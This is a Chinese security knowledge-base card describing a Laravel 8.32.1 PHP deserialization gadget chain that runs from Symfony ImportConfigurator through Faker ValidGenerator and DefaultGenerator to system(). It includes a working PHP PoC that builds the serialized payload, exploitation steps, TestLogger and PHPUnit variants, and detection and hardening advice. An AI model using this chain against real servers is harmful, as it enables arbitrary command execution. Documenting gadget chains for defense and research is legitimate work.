---
id: web-php-deserialization-laravel832-importconfigurator-validgenerator-call-user-func-system
title: Laravel 8.32.1 POP 链：Symfony ImportConfigurator __destruct → Faker ValidGenerator __call → DefaultGenerator __call 得到任意函数调用并 system 执行命令
type: scenario
domain: web
path: web/php/deserialization
technique: laravel832-pop-importconfigurator-validgenerator-call-user-func
tags:
- php
- laravel
- deserialization
- pop-chain
- faker
- symfony
- call-user-func
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V931
  verified_at: '2026-11-17T22:19:47+08:00'
  notes: 已对照原文与 24 张图核对：ImportConfigurator::__destruct -> parent->addCollection 触发 ValidGenerator::__call（call_user_func_array + while call_user_func(validator,res)，maxRetries>=1）-> DefaultGenerator 返回可控 res -> system(dir) 截图成功；TestLogger 变体与 PHPUnit ReturnCallback+Invocation 变体与 exp/截图一致。修正：原文正文 hashRecordThatPasses 为笔误，按图 10/11 源码改为 hasRecordThatPasses 并加注。dedup_review 成立（与 5.1 WindowsPipes->View 入口、5.4/9.1.8 PendingBroadcast 入口及 PoC 不同）。未复跑。
url: /docs/web/php/deserialization/web-php-deserialization-laravel832-importconfigurator-validgenerator-call-user-func-system/
draft: false
kb_aliases:
- Laravel 8.32.1 反序列化链
- ImportConfigurator __destruct
- ValidGenerator __call call_user_func
- DefaultGenerator 任意返回值
- TestLogger hasRecordThatPasses
- PHPUnit ReturnCallback Invocation call_user_func_array
---

## 一句话结论

Laravel 8.32.1（PHP 7.3）上存在一条新的反序列化 POP 链：`Symfony\Component\Routing\Loader\Configurator\ImportConfigurator::__destruct` 执行 `$this->parent->addCollection(...)`，把 parent 设为没有该方法的 `Faker\ValidGenerator` 触发 `__call`；其内部 `call_user_func_array([$generator, $name])` 由 `Faker\DefaultGenerator::__call` 返回任意值 `$res`，随后 `call_user_func($this->validator, $res)` 用攻击者指定的函数与参数调用——validator 设 `system`、默认值设命令，即可在反序列化时执行系统命令。

## 原理

- **入口**：`ImportConfigurator::__destruct()` 执行 `$this->parent->addCollection($this->route);`。`$parent` 属性可控，设为 `Faker\ValidGenerator`（不存在 addCollection 方法）触发 `ValidGenerator::__call('addCollection', [$route])`。
- **ValidGenerator 跳板**：`__call($name, $arguments)` 的核心是：
  ```
  do {
      $res = call_user_func_array([$this->generator, $name], $arguments);
      $i++;
      if ($i > $this->maxRetries) throw new OverflowException(...);
  } while (!call_user_func($this->validator, $res));
  ```
  - `$this->generator` 设为 `Faker\DefaultGenerator`，其 `__call($method, $attributes)` 直接 `return $this->default;`，因此 `$res` 完全可控。
  - `maxRetries` 必须 ≥1：第一次迭代后 `$i=1`，`1 > maxRetries` 为假，才会进入 while 条件执行 `call_user_func($this->validator, $res)`；若 `maxRetries=0` 会在调用 validator 前抛 OverflowException。
  - `validator` 与 `$res` 都可控，即得到 `call_user_func([任意函数名],[任意参数])`；`validator='system'`、`default='whoami'` 即命令执行（原文用 `dir`，截图可见目录输出）。
- **参数倍增变体（同入口换 validator）**：
  - **TestLogger 双跳 call_user_func**：`validator=[Psr\Log\Test\TestLogger,'hasInfoThatPasses']`、`DefaultGenerator->default='call_user_func'`。`TestLogger::__call` 用正则 `(.*)(Debug|Info|Notice|Warning|Error|Critical|Alert|Emergency)(.*)` 把方法名映射成 `hasRecordThatPasses`（`has`+`Info`+`ThatPasses` → `hasRecordThatPasses`），追加 `$level='info'` 后 `call_user_func_array([$this,$genericMethod],$args)`；`hasRecordThatPasses('call_user_func','info')` 遍历 `recordsByLevel['info']`，对每个 `$key=>$rec` 执行 `call_user_func($predicate, $rec, $key)`，即双层 `call_user_func` 把键值/键名继续当函数与参数——配 `recordsByLevel=['info'=>['dir'=>'system']]` 得到 `system('dir')`。原文想借此拼 2 参调用 `create_function`，但该函数在 PHP 7.2+ 已弃用报错。原文正文把该方法写作 `hashRecordThatPasses`，系笔误，`method_exists` 依赖的真实方法名为 `hasRecordThatPasses`。
  - **PHPUnit ReturnCallback + Invocation 完全可控 call_user_func_array**：`validator=[PHPUnit\Framework\MockObject\Stub\ReturnCallback,'invoke']`、默认值设 `PHPUnit\Framework\MockObject\Invocation`（`parameters` 可控）。`ReturnCallback::invoke($invocation)` 执行 `call_user_func_array($this->callback, $invocation->getParameters())`，即完全可控的任意函数 + 任意参数数组（`callback='system'`、`parameters=['dir']` 同样执行成功；原文试 `mbereg_replace` 因弃用报错）。

## 触发条件

- 目标为 Laravel 8.x（文章复现环境 Laravel 8.32.1 + PHP 7.3.20），依赖 `symfony/routing`、`fakerphp/faker` 可自动加载；`ValidGenerator/DefaultGenerator` 位于 faker 包，通常为 require-dev，生产环境视部署方式可能不存在。
- 存在完全可控的 `unserialize()` 输入（文章在入口 PHP 手工加 `unserialize(base64_decode($_REQUEST['mor']))` 作演示点；真实目标需自寻反序列化入口或结合已知 CVE）。
- `maxRetries` ≥ 1；`system` 等函数未被禁用（可换任意可调用函数）。

## 利用步骤

1. 构造对象图：`ImportConfigurator(parent=ValidGenerator(validator='system', generator=DefaultGenerator(default='whoami'), maxRetries=1))`；属性按原类可见性（private/protected）对应序列化。
2. `serialize` 后 base64 编码，提交到反序列化点。
3. PHP 反序列化结束对象销毁时 `__destruct` 触发整条链，执行 `system('whoami')`。
4. 变体：把 `validator`/`default` 换成 TestLogger 或 ReturnCallback 组合，获得多参数/任意参数数组的调用能力。

## PoC

```php
<?php
namespace Symfony\Component\Routing\Loader\Configurator {
    class ImportConfigurator {
        private $parent;
        function __construct($c) { $this->parent = $c; }
    }
}
namespace Faker {
    class DefaultGenerator {
        protected $default;
        function __construct($d) { $this->default = $d; }
    }
    class ValidGenerator {
        protected $generator;
        protected $validator;
        protected $maxRetries;
        function __construct($v, $d) {
            $this->generator = new DefaultGenerator($d);
            $this->maxRetries = 1;
            $this->validator = $v;
        }
    }
}
namespace {
    $o = new Symfony\Component\Routing\Loader\Configurator\ImportConfigurator(
        new Faker\ValidGenerator('system', 'dir')
    );
    echo base64_encode(serialize($o));
}
```

提交形如 `?mor=<base64>`（演示点按目标反序列化入口调整）。

## 变体与关联

- 变体：TestLogger/`hasRecordThatPasses`、PHPUnit `ReturnCallback`+`Invocation` 见原理，两者均已实际执行 `system('dir')`；`create_function`/`mbereg_replace` 的 2/3 参路线在 PHP 7.2+ 因弃用不可用。
- 关联：`web-php-deserialization-laravel51-windowspipes-view-validgenerator-system` 同样以 `ValidGenerator`/`DefaultGenerator` 为跳板到 `call_user_func(validator,res)`，但入口是 WindowsPipes→View、版本为 5.1；本卡入口为 Symfony `ImportConfigurator::__destruct`、版本 8.32.1，PoC 对象图不同。同文另有一条 `EvalLoader` eval 链。
- 说明：这条链是在新版本上绕开已有公开链入口重新挖掘的结果，入口类随 `symfony/routing` 常驻。

## 检测与防御

- 检测：反序列化输入中出现 `Symfony\Component\Routing\Loader\Configurator\ImportConfigurator`、`Faker\ValidGenerator`、`Faker\DefaultGenerator`、`Psr\Log\Test`、`PHPUnit\Framework\MockObject` 等类名；`__destruct` 中把调用转发给不可信属性对象的模式。
- 防御：禁止对不可信输入 `unserialize`（改用 JSON 或带签名的格式）；`unserialize($x, ['allowed_classes'=>[...]])` 白名单；生产部署移除 faker/phpunit/mockery 等 dev 依赖；及时升级框架与依赖；禁用/限制危险函数作纵深。
